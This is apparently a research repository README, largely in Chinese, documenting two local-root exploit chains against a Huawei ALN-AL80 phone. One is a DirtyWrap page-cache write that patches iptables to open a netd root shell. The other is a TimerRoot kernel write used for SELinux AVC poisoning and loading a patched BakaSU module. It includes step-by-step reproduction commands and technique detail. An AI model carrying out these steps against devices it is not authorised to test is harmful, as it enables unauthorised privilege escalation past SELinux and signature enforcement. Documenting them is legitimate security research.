# ALN-AL80 · TimerRoot → BakaSU root → Shizuku as root（+ DirtyWrap → netd root shell）

A detailed, reproducible write-up of a kernel exploit → root hand-off chain on a
**HUAWEI ALN-AL80** (HarmonyOS 4.2.0.226, Android 12, kernel 5.10.43, locked
bootloader, SELinux Enforcing).

Everything here was executed and verified on a real device between
2026-12-20 and 2026-12-21 (Asia/Shanghai). All kernel-side changes are
**memory-only and vanish on reboot**; this is not a persistent unlock.

Two independent root paths are documented:

- **DirtyWrap (CVE-2026-145930)** page-cache write → patched `/system/bin/iptables` →
  netd re-forks it → **uid 0, `u:r:netd:s0` root shell on 127.0.0.1:45678** →
  `docs/09-dirtywrap-netd-root.md`
- **TimerRoot (CVE-2026-98260)** kernel 8-byte write → AVC poisoning → BakaSU LKM → `su` →
  **Shizuku server as root** → `docs/02` … `docs/06`

---

## 结果一览（TL;DR）

| 阶段 | 状态 | 证据 |
|---|---|---|
| DirtyWrap (CVE-2026-145930) → init 域页缓存写、打开 ftrace 事件 / kmsg→trace 桥 | ✅ | `dwpo_exp` / `dwtrace_exp` / `dwbridge_exp` 稳定运行 |
| **DirtyWrap (CVE-2026-145930) → 改 `/system/bin/iptables` 页缓存 → netd 域 root shell（127.0.0.1:45678）** | ✅ | `docs/09-dirtywrap-netd-root.md`：`Uid: 0 0 0 0; CapEff: 0x74ef; CTX=u:r:netd:s0`（Enforcing） |
| TimerRoot (CVE-2026-98260) → 内核 8 字节写原语（零写 / 指针写 / avc 节点下毒） | ✅ | `logs/timer_run18.log` |
| 拿到 uid=0 的进程（DAC root，shell 域） | ✅ | `logs/timer_run18.log`：`uid=0(root) gid=2000(shell) … u:r:shell:s0 ROOT_SHELL_OK` |
| 加载 BakaSU ALN 专用 v7 内核模块（`borrowed_policy=1 allow_shell=1`） | ✅ | `logs/timer_bk6.log`：`MODULE LOADED (rc=0)`，`/proc/modules`: `kernelsu … Live (OE)` |
| BakaSU `su` → `uid=0(root)… context=u:r:shell:s0`，CapEff 满，Seccomp 0 | ✅ | `ksud_bakasu debug su` |
| 把 BakaSU Manager 注册进 manager 链表（ko 内 `do_track_throne` stub） | ✅ | `logs/timer_bk11.log`；`ksumgr`：`GET_MANAGERS total=1  mgr[0] uid=10212` |
| **以 root 身份启动 Shizuku**（`shizuku_server` uid 0，CapEff 满，Seccomp 0） | ✅ | `logs/shizuku_bk17.txt`、`logs/shizuku_starter.log` |
| BakaSU Manager UI 的超级用户授权页面 | ❌ | 见 `docs/04-manager-ui.md`（libsu RootService 读不到 `main.jar`） |
| 写 `/data`、`/data/adb`，Zygisk / 用户态模块，持久化 | ❌ | 见 `docs/08-limits-and-next.md` |

> 关键结论：**这次的 root 是「内核写原语 + 加载了模块 + DAC uid 0」，SELinux 域
> 仍是 `u:r:shell:s0`**。它能加载内核模块（下一步能做很多事），但写 `/data`、
> 跑 Zygisk 这类常规 root 功能还不行。Shizuku 之所以能以 root 跑起来，是因为
> Shizuku 对 root 的要求恰好只是 uid 0 + 全部 capability，不要求换域。

---

## 仓库结构

```
.
├── README.md                     ← 本文件
├── LICENSE                       ← 本仓库自有代码/文档 MIT；第三方见 §许可
├── docs/
│   ├── 01-device.md              ← 设备、内核配置、环境
│   ├── 02-timerroot.md           ← DirtyWrap + TimerRoot 漏洞链、原语、HKIP、AVC 下毒
│   ├── 03-bakasu-load.md         ← BakaSU ko 加载（ko 补丁、borrowed_policy、uargs）
│   ├── 04-manager-ui.md          ← Manager 注册 stub、Manager UI 授权页问题、换域实验
│   ├── 05-shizuku-root.md        ← 以 root 启动 Shizuku 的完整步骤与验证（含日志）
│   ├── 06-reproduce.md           ← 从头复现的完整命令
│   ├── 07-constants.md           ← 地址 / 偏移 / 结构 / 常量
│   ├── 08-limits-and-next.md     ← 权限矩阵、做不到的事、后续路线
│   └── 09-dirtywrap-netd-root.md ← DirtyWrap 页缓存写 → netd 域 uid 0 root shell（45678）
├── src/
│   ├── timer.c                   ← TimerRoot exploit 源码（plant 原语 + modtest 流程）
│   ├── kbuilds.h                 ← 内核 profile 注册表
│   ├── kbuilds/5.10.43-aln.h     ← ALN 5.10.43 的 profile 常量
│   ├── ko_syms.inc               ← 261 个内核符号静态地址（喂给 ko 重定位）
│   ├── ksuprobe.c                ← 最小 KSU ioctl 探针（GET_INFO / GET_MANAGER_APPID…）
│   ├── ksumgr.c                  ← manager 链表 / dynamic-manager ioctl 探针
│   └── dirtywrap/                ← DirtyWrap 5.10.43 适配：dirtywrap_510.c / dw_stage0.c / netd_payload.h / build.sh
├── tools/
│   ├── patch_bakasu_ko.py        ← 对 bakasu-custom.ko 打二进制补丁（可复现同 md5）
│   ├── koelf.py                  ← 小型 ELF/重定位解析库（patch 脚本用）
│   ├── start_shizuku.sh          ← 在 root shell 里以 root 启动 Shizuku
│   ├── run_flow.sh               ← 重启→全流程→启动 Shizuku 的一键脚本（主机侧）
│   ├── gr.c / gr2.c              ← GRANT_ROOT ioctl 探针（看换域后的 Uid / ctx）
└── logs/
    ├── timer_run18.log           ← 首次拿到 uid=0 root shell
    ├── timer_bk6.log             ← BakaSU ko 加载成功 + su
    ├── timer_bk11.log            ← manager stub ko 加载成功
    ├── shizuku_starter.log       ← Shizuku starter 输出（bk11）
    ├── shizuku_logcat_tail.log   ← logcat: Shizuku 连接 Manager / 应用
    ├── shizuku_bk17.txt          ← bk17：shizuku_server 的 Uid/CapEff/Seccomp
    ├── dirtywrap_kernel_evidence.txt  ← DirtyWrap：boot.img 反汇编证据（kTLS、sk_msg、缺修复）
    └── dirtywrap_qemu_test.log        ← DirtyWrap：QEMU 主线 5.10.43 上 dirtywrap_510 demo 自检
```

---

## 一页流程

```
[adb shell, uid 2000, u:r:shell:s0]
  ├─ dwpo_exp        ：DirtyWrap → init 域页缓存写，panic_on_oops/hung_task_panic=0
  ├─ dwtrace_exp     ：8 条 enable_event（kmem / sched / signal）
  └─ dwbridge_exp    ：/dev/kmsg → tracing_mark_write 桥
        ↓
  timer_dev modtest  （TimerRoot CVE-2026-98260）
    1. timer UAF → 8 字节写原语
    2. 下毒 (shell,sid,capability) AVC 节点 mask 0x10080 → setuid(0) 成功
       （commit_creds → hkip_update_xid_root 经 hvc 合法置 HKIP 位）
    3. cap_effective 写 bit16 (CAP_SYS_MODULE)，sig_enforce 清零
    4. init_module(kernelsu_modtest.ko, "borrowed_policy=1 allow_shell=1")
       ← 先 EPERM（SELinux module_load），下毒 (shell,sid,system) 节点 mask 0x20 后 rc=0
        ↓
  /proc/modules: kernelsu … Live (OE)
        ↓
  printf "id\nexit\n" | /data/local/tmp/ksud_bakasu debug su
        → uid=0(root) gid=0(root) … context=u:r:shell:s0   (CapEff=1ffffffffff, Seccomp=0)
        ↓
  start_shizuku.sh   （在 root shell 里）
        → /data/local/tmp/libshizuku.so --apk=<Shizuku base.apk>
        → shizuku_server pid …, Uid 0 0 0 0, CapEff 000001ffffffffff, Seccomp 0,
          domain u:r:shell:s0
        → Shizuku Manager / 应用经 binder 连接上 server
```

---

## 快速开始（详见 `docs/06-reproduce.md`）

```sh
# 0) 准备（一次性）：从 cve43499-aln 的 artifacts 拿 bakasu-custom.ko，
#    用本仓库脚本打补丁（见 docs/03-bakasu-load.md）
python3 tools/patch_bakasu_ko.py bakasu-custom.ko bakasu_aln_mgr.ko \
        --preflight --manager-stub
#    md5 应为 d3211685744dcbc37ae3ec87093e968a

# 1) 设备上预先放好（adb push）：
#    timer_dev / dwpo_exp / dwtrace_exp / dwbridge_exp / reon /
#    ksud_bakasu (libksud.so) / libshizuku.so / start_shizuku.sh

# 2) 一键流程（每次必须先重启）
KO=./bakasu_aln_mgr.ko bash tools/run_flow.sh
```

---

## DirtyWrap 路线快速开始（详见 `docs/09-dirtywrap-netd-root.md`）

```sh
# 编译（aarch64 静态）
cd src/dirtywrap
aarch64-linux-gnu-gcc -O2 -static -s -Wall -Wextra -o dirtywrap_510 dirtywrap_510.c
aarch64-linux-gnu-gcc -O2 -static -s -o dw_stage0 dw_stage0.c

# 推设备（普通 adb shell 即可，不需要 root）
adb push dirtywrap_510 dw_stage0 /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/dirtywrap_510 /data/local/tmp/dw_stage0

# 可选自检 + 拿 netd 域 uid 0 root shell（127.0.0.1:45678）
adb shell /data/local/tmp/dirtywrap_510 check
adb shell /data/local/tmp/dw_stage0 stage0
adb shell /data/local/tmp/dw_stage0 trigger
adb shell /data/local/tmp/dw_stage0 shell id     # Uid 0 0 0 0 ; CapEff 0x74ef ; CTX=u:r:netd:s0
adb shell /data/local/tmp/dw_stage0 restore      # 写回原始页缓存（或重启）
```

---

## 文件哈希

| 文件 | size | md5 |
|---|---:|---|
| `bakasu-custom.ko`（上游输入，来自 cve43499-aln） | 420240 | `d8363ebab9c79b4744fab4317dccd252` |
| `bakasu_aln.ko`（≈ preflight only） | 420240 | `a76d73489041a2deb03bd8f478818b45` |
| `bakasu_aln_mgr.ko`（preflight + manager stub，**推荐**） | 420240 | `d3211685744dcbc37ae3ec87093e968a` |
| `bakasu_aln_sys2.ko`（+ domain=system_server，实验） | 420240 | `408a4ac51746b62fa57f5dbf41083259` |
| `bakasu_aln_app.ko`（+ domain=untrusted_app + fsuid 10212，实验） | 420240 | `3d9e5075a0d0925f0ed69aaf0d11cdfd` |
| `libshizuku.so`（Shizuku APK 内 `lib/arm64/libshizuku.so`） | 16680 | `24cfabcfe55e665fecae845bccde7111` |
| `timer_dev`（含本仓库 `src/timer.c`） | 942024 | `0518f003e34df97de83ff8ab9d832415` |
| `dirtywrap_510`（`src/dirtywrap/` 编译产物） | 663464 | `1f03323ffff0dc355b7b188581c89590` |
| `dw_stage0`（`src/dirtywrap/` 编译产物） | 729016 | `ddfcba55c5a0fcd870147415c20f65b1` |

`bakasu_aln_mgr.ko` 可由 `tools/patch_bakasu_ko.py` 从上游 `bakasu-custom.ko`
逐字节复现（脚本校验 md5）。

---

## 许可与声明

- 本仓库的**自有**文档与代码（`docs/`、`src/`、`tools/`、`logs/`）采用 MIT。
- **不随仓库分发**第三方二进制：
  - BakaSU `.ko` 与 `libksud.so` 是 GPLv3（BakaSU 上游 commit `5d6d1843`，
    ALN 适配产物来自 `cve43499-aln` 项目），仓库只提供补丁脚本与哈希；
  - BakaSU Manager APK、Shizuku（Apache-2.0）及其 `libshizuku.so` 同样不随仓库分发；
  - 请从各自的上游/原始出处获取，并遵守其许可。
- 仅在一台**自己拥有**的测试设备上操作，未解锁 bootloader、未修改任何分区。
- 这是研究与学习记录。请只在你有权测试的设备上使用；不当使用后果自负。
